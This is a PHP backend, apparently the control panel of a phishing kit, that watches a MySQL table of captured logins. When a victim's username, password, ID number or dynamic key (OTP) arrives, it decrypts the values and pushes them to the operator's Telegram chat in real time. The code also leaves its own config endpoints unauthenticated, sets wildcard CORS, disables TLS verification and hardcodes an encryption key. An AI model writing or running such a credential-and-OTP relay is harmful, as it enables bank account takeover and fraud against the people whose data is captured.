<?php
header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'OPTIONS') {
    exit(0);
}

$configFile = __DIR__ . '/config.json';

function getConfig() {
    global $configFile;
    if (!file_exists($configFile)) {
        $default = [
            'db' => [
                'host' => 'localhost',
                'port' => '3306',
                'user' => 'root',
                'password' => '',
                'database' => 'test',
                'table' => 'pedidos',
                'id_column' => 'id',
                'date_column' => 'created_at'
            ],
            'telegram' => [
                'enabled' => true,
                'bot_token' => '',
                'chat_id' => ''
            ],
            'monitor' => [
                'interval_seconds' => 3,
                'last_seen_id' => 0
            ]
        ];
        file_put_contents($configFile, json_encode($default, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES));
        return $default;
    }
    return json_decode(file_get_contents($configFile), true);
}

function saveConfig($config) {
    global $configFile;
    return file_put_contents($configFile, json_encode($config, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES));
}

function getDbConnection($customDb = null) {
    if (!extension_loaded('pdo_mysql')) {
        throw new Exception('La extensión PHP pdo_mysql no está habilitada en este servidor.');
    }

    $config = getConfig();
    $db = $customDb ? $customDb : $config['db'];
    
    $host = $db['host'] ?? 'localhost';
    $port = $db['port'] ?? '3306';
    $dbname = $db['database'] ?? '';
    $user = $db['user'] ?? 'root';
    $pass = $db['password'] ?? '';

    $dsn = "mysql:host={$host};port={$port}" . ($dbname ? ";dbname={$dbname}" : "") . ";charset=utf8mb4";
    $options = [
        PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
        PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
        PDO::ATTR_TIMEOUT => 3
    ];
    return new PDO($dsn, $user, $pass, $options);
}

function sendTelegramMessage($text, $token = null, $chatId = null) {
    $config = getConfig();
    $botToken = $token ?: ($config['telegram']['bot_token'] ?? '');
    $targetChat = $chatId ?: ($config['telegram']['chat_id'] ?? '');

    if (empty($botToken) || empty($targetChat)) {
        return [
            'success' => false,
            'message' => 'Token del Bot o Chat ID no configurados'
        ];
    }

    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    $postData = [
        'chat_id' => $targetChat,
        'text' => $text,
        'parse_mode' => 'HTML',
        'disable_notification' => false // Garantiza que suene fuerte en el dispositivo
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($postData));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_IPRESOLVE, CURL_IPRESOLVE_V4);
    curl_setopt($ch, CURLOPT_TCP_NODELAY, 1);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 2);
    curl_setopt($ch, CURLOPT_TIMEOUT, 4);
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $curlError = curl_error($ch);
    curl_close($ch);

    if ($curlError) {
        return ['success' => false, 'message' => 'Error de conexión: ' . $curlError];
    }

    $resData = json_decode($response, true);
    if ($httpCode === 200 && isset($resData['ok']) && $resData['ok']) {
        return ['success' => true, 'response' => $resData];
    } else {
        $desc = $resData['description'] ?? 'Error desconocido';
        return ['success' => false, 'message' => "Telegram respondió: {$desc} (Código {$httpCode})"];
    }
}

function desencriptarDato($data, $key = null) {
    if (empty($data) || !is_string($data)) {
        return $data;
    }
    $cfg = getConfig();
    if (isset($cfg['security']['auto_decrypt']) && !$cfg['security']['auto_decrypt']) {
        return $data;
    }
    if (!$key) {
        $key = $cfg['security']['encryption_key'] ?? 'k9#vL2$pQ8!mZ1@wR5&xT4*yA7^cB3+e';
    }
    $decoded = base64_decode($data, true);
    if ($decoded !== false && strpos($decoded, '::') !== false) {
        $parts = explode('::', $decoded, 2);
        if (count($parts) === 2) {
            $decrypted = openssl_decrypt($parts[0], 'aes-256-cbc', $key, 0, $parts[1]);
            if ($decrypted !== false && $decrypted !== '') {
                return $decrypted;
            }
        }
    }
    return $data;
}

function desencriptarFila($row, $key = null) {
    if (!is_array($row)) return $row;
    $clean = [];
    foreach ($row as $k => $v) {
        $clean[$k] = is_string($v) ? desencriptarDato($v, $key) : $v;
    }
    return $clean;
}

function isFieldEmpty($val) {
    if ($val === null) return true;
    $str = trim((string)$val);
    return $str === '' || $str === '0000-00-00' || $str === '0000-00-00 00:00:00';
}

function getSystemIgnoredColumns($idCol) {
    return [strtolower((string)$idCol), 'created_at', 'updated_at', 'fecha_registro'];
}

function computeRowFieldHashes($row, $idCol) {
    $ignored = getSystemIgnoredColumns($idCol);
    $hashes = [];
    foreach ($row as $k => $v) {
        if (in_array(strtolower((string)$k), $ignored, true)) continue;
        if (!is_scalar($v)) continue;
        if (!isFieldEmpty($v)) {
            $hashes[$k] = md5(trim((string)$v));
        }
    }
    return $hashes;
}

function detectChangedColumns($prevHashes, $currHashes) {
    $changed = [];
    if (!is_array($prevHashes)) $prevHashes = [];
    foreach ($currHashes as $col => $hash) {
        if (!isset($prevHashes[$col]) || $prevHashes[$col] !== $hash) {
            $changed[] = $col;
        }
    }
    return $changed;
}

function getTableColumnsInfo($pdo, $table) {
    $colsStmt = $pdo->query("SHOW COLUMNS FROM `{$table}`");
    return $colsStmt->fetchAll(PDO::FETCH_ASSOC);
}

function detectTimestampDateColumn($colsInfo) {
    $candidates = ['updated_at', 'fecha_registro', 'created_at', 'registro'];
    foreach ($candidates as $cand) {
        foreach ($colsInfo as $ci) {
            if (strtolower($ci['Field']) === $cand) {
                $type = strtolower($ci['Type'] ?? '');
                if (strpos($type, 'datetime') !== false || strpos($type, 'timestamp') !== false) {
                    return $ci['Field'];
                }
            }
        }
    }
    return null;
}

function formatColumnLabel($col) {
    $map = [
        'usuario' => '👤 Usuario',
        'user' => '👤 Usuario',
        'username' => '👤 Usuario',
        'cliente' => '👤 Cliente',
        'tipo_documento' => '🪪 Tipo Documento',
        'numero' => '🔢 Número',
        'documento' => '🪪 Documento',
        'fecha' => '📅 Fecha',
        'clave' => '🔑 Clave',
        'password' => '🔑 Contraseña',
        'pass' => '🔑 Contraseña',
        'clave1' => '🔑 Clave 1',
        'clave2' => '⚡ Clave 2',
        'clave_dinamica' => '⚡ Clave Dinámica',
        'otp' => '⚡ OTP / Dinámica',
        'dinamica' => '⚡ Clave Dinámica',
        'token' => '⚡ Token',
        'ip' => '🌐 IP',
        'ip_address' => '🌐 IP',
    ];
    $lower = strtolower((string)$col);
    if (isset($map[$lower])) return $map[$lower];
    return '• ' . ucwords(str_replace('_', ' ', (string)$col));
}

function formatTelegramAlert($row, $table, $idCol, $isUpdate = false, $changedCols = []) {
    $r = desencriptarFila($row);
    $rId = $r[$idCol] ?? 'N/A';

    $otpKeys = ['clave_dinamica', 'clave2', 'otp', 'dinamica', 'token'];
    $hasOtpChange = false;
    foreach ($changedCols as $cc) {
        if (in_array(strtolower((string)$cc), $otpKeys, true)) {
            $hasOtpChange = true;
            break;
        }
    }

    if ($isUpdate) {
        if ($hasOtpChange) {
            $text = "⚡ <b>¡MOVIMIENTO / CLAVE DINÁMICA RECIBIDA!</b>\n";
        } else {
            $text = "🔄 <b>¡MOVIMIENTO DETECTADO!</b>\n";
        }
        if (!empty($changedCols)) {
            $labels = array_map(function($c) {
                return htmlspecialchars(ucwords(str_replace('_', ' ', (string)$c)));
            }, $changedCols);
            $text .= "Actualizado en <code>{$table}</code>: <b>" . implode(', ', $labels) . "</b>\n\n";
        } else {
            $text .= "Se actualizó un registro en <code>{$table}</code>.\n\n";
        }
    } else {
        $text = "🚨 <b>¡NUEVO REGISTRO DETECTADO!</b>\n";
        $text .= "Nuevo ingreso en la tabla <code>{$table}</code>.\n\n";
    }

    $text .= "🔹 <b>ID:</b> <code>#{$rId}</code>\n";

    $ignored = getSystemIgnoredColumns($idCol);
    $optionalOnlyIfPresent = ['ip', 'ip_address'];

    foreach ($r as $k => $v) {
        $lowerK = strtolower((string)$k);
        if (in_array($lowerK, $ignored, true)) continue;
        if (!is_scalar($v) && $v !== null) continue;

        $isEmpty = isFieldEmpty($v);
        if ($isEmpty && in_array($lowerK, $optionalOnlyIfPresent, true)) {
            continue;
        }

        $label = formatColumnLabel($k);
        $isNewlyChanged = in_array($k, $changedCols, true);

        if (!$isEmpty) {
            $valStr = (string)$v;
            if (strlen($valStr) > 120) $valStr = substr($valStr, 0, 120) . '...';
            $badge = $isNewlyChanged ? ' 🆕' : '';
            $text .= "{$label}: <code>" . htmlspecialchars($valStr) . "</code>{$badge}\n";
        } else {
            $text .= "{$label}: <i>⏳ Esperando...</i>\n";
        }
    }

    $text .= "\n⏱ " . date('H:i:s d/m/Y');
    return $text;
}

$action = $_GET['action'] ?? ($_POST['action'] ?? '');

if (!empty($action)) {
    try {
        switch ($action) {
        case 'get_config':
            echo json_encode(['success' => true, 'config' => getConfig()]);
            break;

        case 'save_config':
            $input = json_decode(file_get_contents('php://input'), true);
            if (!$input) {
                $input = $_POST;
            }
            if (!$input) {
                throw new Exception("Datos de configuración inválidos");
            }

            $current = getConfig();
            if (isset($input['db'])) $current['db'] = array_merge($current['db'], $input['db']);
            if (isset($input['telegram'])) $current['telegram'] = array_merge($current['telegram'], $input['telegram']);
            if (isset($input['monitor'])) $current['monitor'] = array_merge($current['monitor'], $input['monitor']);
            if (isset($input['security'])) $current['security'] = array_merge($current['security'] ?? [], $input['security']);
            
            saveConfig($current);
            echo json_encode(['success' => true, 'message' => 'Configuración guardada correctamente', 'config' => $current]);
            break;

        case 'test_db':
            $input = json_decode(file_get_contents('php://input'), true);
            $dbParams = $input['db'] ?? null;
            $pdo = getDbConnection($dbParams);
            
            $cfg = getConfig();
            $table = $dbParams['table'] ?? $cfg['db']['table'];
            $database = $dbParams['database'] ?? $cfg['db']['database'];

            // Comprobar si existe la base de datos y la tabla
            $stmt = $pdo->query("SELECT DATABASE() as current_db");
            $currDb = $stmt->fetch()['current_db'];

            $tableExists = false;
            $availableTables = [];
            try {
                $availableTables = $pdo->query("SHOW TABLES")->fetchAll(PDO::FETCH_COLUMN);
            } catch (Exception $e) {}

            if ($table && $database) {
                $checkTable = $pdo->prepare("SELECT COUNT(*) FROM information_schema.tables WHERE table_schema = ? AND table_name = ?");
                $checkTable->execute([$database, $table]);
                $tableExists = ($checkTable->fetchColumn() > 0);
            }

            echo json_encode([
                'success' => true,
                'message' => 'Conexión a MySQL exitosa',
                'current_db' => $currDb,
                'table_exists' => $tableExists,
                'tables' => $availableTables
            ]);
            break;

        case 'test_telegram':
            $input = json_decode(file_get_contents('php://input'), true);
            $token = $input['bot_token'] ?? null;
            $chatId = $input['chat_id'] ?? null;

            $now = date('H:i:s d/m/Y');
            $msg = "🔔 <b>¡PRUEBA DE SONIDO Y ALERTA!</b>\n\n"
                 . "Esta es una notificación de prueba para verificar que el sonido suena correctamente en tu PC y Celular.\n"
                 . "⏱ Hora: <code>{$now}</code>\n"
                 . "✅ ¡La conexión con tu base de datos y Telegram está activa!";

            $result = sendTelegramMessage($msg, $token, $chatId);
            echo json_encode($result);
            break;

        case 'detect_chat_id':
            $input = json_decode(file_get_contents('php://input'), true);
            $cfg = getConfig();
            $token = $input['bot_token'] ?? ($_GET['bot_token'] ?? ($cfg['telegram']['bot_token'] ?? ''));
            if (!$token) {
                throw new Exception("Token de bot no proporcionado.");
            }
            $url = "https://api.telegram.org/bot{$token}/getUpdates";
            $ch = curl_init($url);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            curl_setopt($ch, CURLOPT_TIMEOUT, 6);
            $res = curl_exec($ch);
            curl_close($ch);

            $data = json_decode($res, true);
            if (!empty($data['result']) && is_array($data['result'])) {
                // Tomar el último mensaje recibido
                $last = end($data['result']);
                $cId = $last['message']['chat']['id'] ?? ($last['channel_post']['chat']['id'] ?? ($last['my_chat_member']['chat']['id'] ?? null));
                $uName = $last['message']['chat']['first_name'] ?? ($last['message']['from']['first_name'] ?? 'Usuario');
                if ($cId) {
                    echo json_encode([
                        'success' => true,
                        'chat_id' => (string)$cId,
                        'name' => $uName,
                        'message' => "¡Detectado chat de {$uName} (ID: {$cId})!"
                    ]);
                    break;
                }
            }
            echo json_encode([
                'success' => false,
                'message' => 'No se detectó ningún mensaje aún. Abre tu bot en Telegram y presiona INICIAR (o envíale cualquier mensaje).'
            ]);
            break;

        case 'check_db':
            $config = getConfig();
            $db = $config['db'];
            $table = $db['table'];
            $idCol = $db['id_column'];
            $lastSeenId = (int)($config['monitor']['last_seen_id'] ?? 0);
            $lastSeenTime = $config['monitor']['last_seen_time'] ?? '';
            $notifiedOtps = $config['monitor']['notified_otps'] ?? [];
            if (!is_array($notifiedOtps)) $notifiedOtps = [];
            $tgNotifiedIds = $config['monitor']['tg_notified_ids'] ?? [];
            if (!is_array($tgNotifiedIds)) $tgNotifiedIds = [];
            $rowSnapshots = $config['monitor']['row_snapshots'] ?? null;
            $snapshotsUninitialized = !is_array($rowSnapshots);
            if ($snapshotsUninitialized) $rowSnapshots = [];

            // Soporte multi-dispositivo: cada navegador envía su propio puntero
            $isClientQuery = isset($_GET['client_last_id']) && $_GET['client_last_id'] !== '';
            $clientLastId = $isClientQuery ? (int)$_GET['client_last_id'] : null;
            $isInit = isset($_GET['init']) && $_GET['init'] == '1';

            $pdo = getDbConnection();

            // Detectar columnas de la tabla
            $colsInfo = getTableColumnsInfo($pdo, $table);
            $cols = array_map(function($ci) { return $ci['Field']; }, $colsInfo);

            // Detectar columna de OTP / Clave dinámica
            $otpCol = null;
            foreach (['clave_dinamica', 'clave2', 'otp', 'dinamica', 'token'] as $cand) {
                if (in_array($cand, $cols, true)) {
                    $otpCol = $cand;
                    break;
                }
            }

            // Detectar columna de fecha tipo DATETIME/TIMESTAMP
            $dateCol = detectTimestampDateColumn($colsInfo);

            // Obtener el ID máximo actual en la tabla
            $maxStmt = $pdo->query("SELECT COALESCE(MAX(`{$idCol}`), 0) as max_id FROM `{$table}`");
            $currentMaxId = (int)$maxStmt->fetch()['max_id'];

            // Obtener las últimas 25 filas para detectar movimientos en cualquier campo
            $recentStmt = $pdo->query("SELECT * FROM `{$table}` ORDER BY `{$idCol}` DESC LIMIT 25");
            $rawRecentRows = $recentStmt->fetchAll();
            $recentRows = [];
            foreach ($rawRecentRows as $rr) {
                $recentRows[] = desencriptarFila($rr);
            }

            // Si es inicialización del navegador (primer inicio en cualquier PC o Celular)
            if ($isInit || ($isClientQuery && $clientLastId < 0)) {
                $existingOtps = [];
                if ($otpCol) {
                    $existingOtpStmt = $pdo->query("SELECT `{$idCol}`, `{$otpCol}` FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != ''");
                    while ($eR = $existingOtpStmt->fetch()) {
                        $existingOtps[] = $eR[$idCol] . ':' . trim((string)$eR[$otpCol]);
                    }
                }
                // Si el servidor aún no tenía snapshots, inicializarlos en silencio
                if ($snapshotsUninitialized) {
                    foreach ($recentRows as $rr) {
                        $rrId = (string)($rr[$idCol] ?? '');
                        if ($rrId !== '') {
                            $rowSnapshots[$rrId] = computeRowFieldHashes($rr, $idCol);
                        }
                    }
                    $config['monitor']['row_snapshots'] = $rowSnapshots;
                    saveConfig($config);
                }
                echo json_encode([
                    'success' => true,
                    'new_records' => [],
                    'otp_updates' => [],
                    'recent_rows' => [],
                    'initial_snapshots' => $recentRows,
                    'columns' => $cols,
                    'existing_otps' => $existingOtps,
                    'last_seen_id' => $currentMaxId,
                    'count' => 0,
                    'message' => "Cliente sincronizado al ID {$currentMaxId}."
                ]);
                break;
            }

            // Si el puntero del servidor nunca se ha inicializado o faltan snapshots
            if ($lastSeenId <= 0 || $snapshotsUninitialized) {
                if ($lastSeenId <= 0) {
                    $lastSeenId = $currentMaxId;
                    $config['monitor']['last_seen_id'] = $currentMaxId;
                }

                if ($dateCol && empty($config['monitor']['last_seen_time'])) {
                    $timeStmt = $pdo->query("SELECT COALESCE(MAX(`{$dateCol}`), NOW()) as max_time FROM `{$table}`");
                    $config['monitor']['last_seen_time'] = (string)$timeStmt->fetch()['max_time'];
                }

                if ($otpCol) {
                    $existingOtpStmt = $pdo->query("SELECT `{$idCol}`, `{$otpCol}` FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != ''");
                    while ($eR = $existingOtpStmt->fetch()) {
                        $eKey = $eR[$idCol] . ':' . trim((string)$eR[$otpCol]);
                        if (!in_array($eKey, $notifiedOtps, true)) {
                            $notifiedOtps[] = $eKey;
                        }
                    }
                    $config['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);
                }

                foreach ($recentRows as $rr) {
                    $rrId = (string)($rr[$idCol] ?? '');
                    if ($rrId !== '' && !isset($rowSnapshots[$rrId])) {
                        $rowSnapshots[$rrId] = computeRowFieldHashes($rr, $idCol);
                    }
                }
                $config['monitor']['row_snapshots'] = $rowSnapshots;
                saveConfig($config);
            }

            // Determinar qué ID base consultar
            $effectiveLastId = $isClientQuery ? $clientLastId : $lastSeenId;

            // Auto-recuperación si la tabla fue vaciada o reiniciada
            if ($currentMaxId < $effectiveLastId) {
                $effectiveLastId = $currentMaxId;
                if (!$isClientQuery) {
                    $config['monitor']['last_seen_id'] = $currentMaxId;
                    $config['monitor']['row_snapshots'] = [];
                    saveConfig($config);
                }
            }

            // 1. Buscar nuevos registros
            $newRecords = [];
            $newRecordIds = [];
            $highestId = $effectiveLastId;
            $newSeenTime = $lastSeenTime;

            $query = "SELECT * FROM `{$table}` WHERE `{$idCol}` > ? ORDER BY `{$idCol}` ASC LIMIT 50";
            $stmt = $pdo->prepare($query);
            $stmt->execute([$effectiveLastId]);
            $rawRows = $stmt->fetchAll();

            foreach ($rawRows as $row) {
                $rowId = (int)($row[$idCol] ?? 0);
                if ($rowId > $highestId) {
                    $highestId = $rowId;
                }
                $decrypted = desencriptarFila($row);
                $newRecords[] = $decrypted;
                $newRecordIds[] = (string)$rowId;

                if ($dateCol && !empty($row[$dateCol])) {
                    if (empty($newSeenTime) || $row[$dateCol] > $newSeenTime) {
                        $newSeenTime = $row[$dateCol];
                    }
                }

                if ($otpCol && !empty($row[$otpCol])) {
                    $otpVal = trim((string)$row[$otpCol]);
                    $otpKey = $rowId . ':' . $otpVal;
                    if (!in_array($otpKey, $notifiedOtps, true)) {
                        $notifiedOtps[] = $otpKey;
                    }
                }
            }

            // 2. Buscar actualizaciones de Clave Dinámica / OTP (compatibilidad)
            $otpUpdates = [];
            if ($otpCol) {
                foreach ($recentRows as $r) {
                    $otpValue = trim((string)($r[$otpCol] ?? ''));
                    if (!isFieldEmpty($otpValue)) {
                        $otpUpdates[] = $r;
                    }
                }
            }

            // 3. Notificación a Telegram (Deduplicada en el servidor: nuevos registros + cualquier movimiento en campos)
            $telegramChanged = false;
            $snapshotsChanged = false;
            $tgEnabled = !empty($config['telegram']['enabled']) && !empty($config['telegram']['bot_token']);

            // 3a. Telegram para nuevos registros
            foreach ($newRecords as $r) {
                $rId = $r[$idCol] ?? 0;
                $rIdKey = (string)$rId;
                $currHashes = computeRowFieldHashes($r, $idCol);

                if ($tgEnabled && !in_array($rId, $tgNotifiedIds)) {
                    $text = formatTelegramAlert($r, $table, $idCol, false, []);
                    sendTelegramMessage($text);
                    $tgNotifiedIds[] = $rId;
                    $telegramChanged = true;
                }
                $rowSnapshots[$rIdKey] = $currHashes;
                $snapshotsChanged = true;
            }

            // 3b. Telegram para movimientos/actualizaciones en cualquier campo de registros recientes
            foreach ($recentRows as $r) {
                $rId = $r[$idCol] ?? 0;
                $rIdKey = (string)$rId;
                if ($rIdKey === '' || in_array($rIdKey, $newRecordIds, true)) {
                    continue;
                }
                $currHashes = computeRowFieldHashes($r, $idCol);
                if (!isset($rowSnapshots[$rIdKey])) {
                    // Registro existente sin snapshot previo: guardar baseline sin alertar
                    $rowSnapshots[$rIdKey] = $currHashes;
                    $snapshotsChanged = true;
                    continue;
                }
                $changedCols = detectChangedColumns($rowSnapshots[$rIdKey], $currHashes);
                if (!empty($changedCols)) {
                    if ($tgEnabled) {
                        $text = formatTelegramAlert($r, $table, $idCol, true, $changedCols);
                        sendTelegramMessage($text);
                        $telegramChanged = true;
                    }
                    if ($otpCol && !isFieldEmpty($r[$otpCol] ?? '')) {
                        $otpKey = $rId . ':' . trim((string)$r[$otpCol]);
                        if (!in_array($otpKey, $notifiedOtps, true)) {
                            $notifiedOtps[] = $otpKey;
                            $telegramChanged = true;
                        }
                    }
                    $rowSnapshots[$rIdKey] = $currHashes;
                    $snapshotsChanged = true;
                }
            }

            // Limitar tamaño de row_snapshots a las últimas 60 entradas
            if ($snapshotsChanged && count($rowSnapshots) > 60) {
                $rowSnapshots = array_slice($rowSnapshots, -60, null, true);
            }

            // Actualizar config en disco
            $cfgChanged = $telegramChanged || $snapshotsChanged;
            if (!$isClientQuery) {
                if ($highestId > $lastSeenId) {
                    $config['monitor']['last_seen_id'] = $highestId;
                    $cfgChanged = true;
                }
            }
            if (!empty($newSeenTime) && $newSeenTime !== $lastSeenTime) {
                $config['monitor']['last_seen_time'] = $newSeenTime;
                $cfgChanged = true;
            }
            if ($telegramChanged) {
                $config['monitor']['tg_notified_ids'] = array_slice($tgNotifiedIds, -300);
                $config['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);
            }
            if ($snapshotsChanged) {
                $config['monitor']['row_snapshots'] = $rowSnapshots;
            }
            if ($cfgChanged) {
                saveConfig($config);
            }

            echo json_encode([
                'success' => true,
                'new_records' => $newRecords,
                'otp_updates' => $otpUpdates,
                'recent_rows' => $recentRows,
                'columns' => $cols,
                'count' => count($newRecords),
                'last_seen_id' => max($highestId, $currentMaxId),
                'last_seen_time' => $newSeenTime
            ]);
            break;

        case 'simulate_insert':
            // Crea la tabla de prueba si no existe e inserta un nuevo registro
            $config = getConfig();
            $db = $config['db'];
            $table = $db['table'];
            $idCol = $db['id_column'];

            $pdo = getDbConnection();

            // Detectar columnas de la tabla
            $colsStmt = $pdo->query("SHOW COLUMNS FROM `{$table}`");
            $cols = $colsStmt->fetchAll(PDO::FETCH_COLUMN);

            if (in_array('tipo_documento', $cols, true) && in_array('numero', $cols, true)) {
                $tipos = ['CC', 'CE', 'TI', 'PAS'];
                $randomTipo = $tipos[array_rand($tipos)];
                $randomNum = (string)rand(10000000, 99999999);
                $randomFecha = date('Y-m-d');
                $insertSql = "INSERT INTO `{$table}` (`tipo_documento`, `numero`, `fecha`, `clave1`, `clave2`) VALUES (?, ?, ?, '', '')";
                $stmt = $pdo->prepare($insertSql);
                $stmt->execute([$randomTipo, $randomNum, $randomFecha]);
                $insertedId = $pdo->lastInsertId();

                echo json_encode([
                    'success' => true,
                    'message' => "Registro simulado insertado con ID #{$insertedId} ({$randomTipo} {$randomNum} - claves esperando)",
                    'inserted_id' => $insertedId,
                    'cliente' => "{$randomTipo} {$randomNum}",
                    'total' => 'N/A'
                ]);
                break;
            }

            if (in_array('usuario', $cols) && in_array('clave', $cols)) {
                $nombres = ['carlos_m', 'maria_g', 'juan_r', 'ana_f', 'pedro_p', 'laura_o'];
                $randomUser = $nombres[array_rand($nombres)];
                $randomPass = (string)rand(1000, 9999);
                $randomIp = '190.84.' . rand(10, 200) . '.' . rand(1, 254);

                $key = $config['security']['encryption_key'] ?? 'k9#vL2$pQ8!mZ1@wR5&xT4*yA7^cB3+e';
                $iv = openssl_random_pseudo_bytes(16);
                $uEnc = base64_encode(openssl_encrypt($randomUser, 'aes-256-cbc', $key, 0, $iv) . '::' . $iv);
                $pEnc = base64_encode(openssl_encrypt($randomPass, 'aes-256-cbc', $key, 0, $iv) . '::' . $iv);

                $hasIp = in_array('ip', $cols);
                if ($hasIp) {
                    $insertSql = "INSERT INTO `{$table}` (`usuario`, `clave`, `ip`, `created_at`, `updated_at`) VALUES (?, ?, ?, NOW(), NOW())";
                    $stmt = $pdo->prepare($insertSql);
                    $stmt->execute([$uEnc, $pEnc, $randomIp]);
                } else {
                    $insertSql = "INSERT INTO `{$table}` (`usuario`, `clave`, `created_at`, `updated_at`) VALUES (?, ?, NOW(), NOW())";
                    $stmt = $pdo->prepare($insertSql);
                    $stmt->execute([$uEnc, $pEnc]);
                }
                $insertedId = $pdo->lastInsertId();

                echo json_encode([
                    'success' => true,
                    'message' => "Registro simulado insertado con ID #{$insertedId} (Usuario: {$randomUser})",
                    'inserted_id' => $insertedId,
                    'cliente' => $randomUser,
                    'total' => 'N/A'
                ]);
                break;
            }

            // Crear tabla estándar si no existe
            $createSql = "CREATE TABLE IF NOT EXISTS `{$table}` (
                `{$idCol}` INT AUTO_INCREMENT PRIMARY KEY,
                `cliente` VARCHAR(100) DEFAULT 'Cliente Ejemplo',
                `total` DECIMAL(10,2) DEFAULT '150.00',
                `estado` VARCHAR(50) DEFAULT 'Pendiente',
                `created_at` DATETIME DEFAULT CURRENT_TIMESTAMP
            ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;";
            $pdo->exec($createSql);

            // Insertar registro simulado
            $nombres = ['Carlos Mendoza', 'María Gómez', 'Juan Rodríguez', 'Ana Fernández', 'Pedro Pascal', 'Laura Ortiz'];
            $randomName = $nombres[array_rand($nombres)];
            $randomTotal = number_format(rand(20, 500) + (rand(0, 99) / 100), 2, '.', '');

            $insertSql = "INSERT INTO `{$table}` (`cliente`, `total`, `estado`, `created_at`) 
                          VALUES (?, ?, 'Nuevo Pedido', NOW())";
            $stmt = $pdo->prepare($insertSql);
            $stmt->execute([$randomName, $randomTotal]);
            $insertedId = $pdo->lastInsertId();

            echo json_encode([
                'success' => true,
                'message' => "Registro simulado insertado con ID #{$insertedId}",
                'inserted_id' => $insertedId,
                'cliente' => $randomName,
                'total' => $randomTotal
            ]);
            break;

        case 'reset_pointer':
            // Reinicia el apuntador de last_seen_id al máximo actual o a 0
            $config = getConfig();
            $db = $config['db'];
            $table = $db['table'];
            $idCol = $db['id_column'];

            try {
                $pdo = getDbConnection();
                $stmt = $pdo->query("SELECT COALESCE(MAX(`{$idCol}`), 0) as max_id FROM `{$table}`");
                $maxId = (int)$stmt->fetch()['max_id'];

                $colsInfo = getTableColumnsInfo($pdo, $table);
                $cols = array_map(function($ci) { return $ci['Field']; }, $colsInfo);

                $otpCol = null;
                foreach (['clave_dinamica', 'clave2', 'otp', 'dinamica', 'token'] as $cand) {
                    if (in_array($cand, $cols, true)) {
                        $otpCol = $cand;
                        break;
                    }
                }

                $notifiedOtps = [];
                if ($otpCol) {
                    $existingOtpStmt = $pdo->query("SELECT `{$idCol}`, `{$otpCol}` FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != ''");
                    while ($eR = $existingOtpStmt->fetch()) {
                        $notifiedOtps[] = $eR[$idCol] . ':' . trim((string)$eR[$otpCol]);
                    }
                }
                $config['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);

                $rowSnapshots = [];
                $recentStmt = $pdo->query("SELECT * FROM `{$table}` ORDER BY `{$idCol}` DESC LIMIT 25");
                while ($rr = $recentStmt->fetch()) {
                    $rrDec = desencriptarFila($rr);
                    $rrId = (string)($rrDec[$idCol] ?? '');
                    if ($rrId !== '') {
                        $rowSnapshots[$rrId] = computeRowFieldHashes($rrDec, $idCol);
                    }
                }
                $config['monitor']['row_snapshots'] = $rowSnapshots;

                $dateCol = detectTimestampDateColumn($colsInfo);
                if ($dateCol) {
                    $timeStmt = $pdo->query("SELECT COALESCE(MAX(`{$dateCol}`), NOW()) as max_time FROM `{$table}`");
                    $config['monitor']['last_seen_time'] = (string)$timeStmt->fetch()['max_time'];
                }
            } catch (Exception $e) {
                $maxId = 0;
            }

            $config['monitor']['last_seen_id'] = $maxId;
            saveConfig($config);

            echo json_encode([
                'success' => true,
                'message' => "Puntero sincronizado al ID actual: {$maxId}",
                'last_seen_id' => $maxId,
                'last_seen_time' => $config['monitor']['last_seen_time'] ?? ''
            ]);
            break;

        case 'notify':
            // Endpoint Webhook para que cualquier otro proyecto envíe una alerta directamente
            $input = json_decode(file_get_contents('php://input'), true);
            $msg = $input['mensaje'] ?? ($_POST['mensaje'] ?? ($_GET['mensaje'] ?? ''));
            $titulo = $input['titulo'] ?? ($_POST['titulo'] ?? ($_GET['titulo'] ?? '¡NUEVO REGISTRO!'));

            if (empty($msg)) {
                throw new Exception("El campo 'mensaje' es obligatorio.");
            }

            $texto = "🚨 <b>" . htmlspecialchars($titulo) . "</b>\n\n";
            $texto .= htmlspecialchars($msg) . "\n\n";
            $texto .= "⏱ " . date('H:i:s d/m/Y');

            $sendRes = sendTelegramMessage($texto);
            echo json_encode([
                'success' => true,
                'message' => 'Alerta enviada correctamente al celular y PC',
                'telegram' => $sendRes
            ]);
            break;

        default:
            echo json_encode(['success' => false, 'message' => 'Acción no reconocida']);
            break;
    }
} catch (Throwable $e) {
    echo json_encode([
        'success' => false,
        'message' => $e->getMessage()
    ]);
}
}

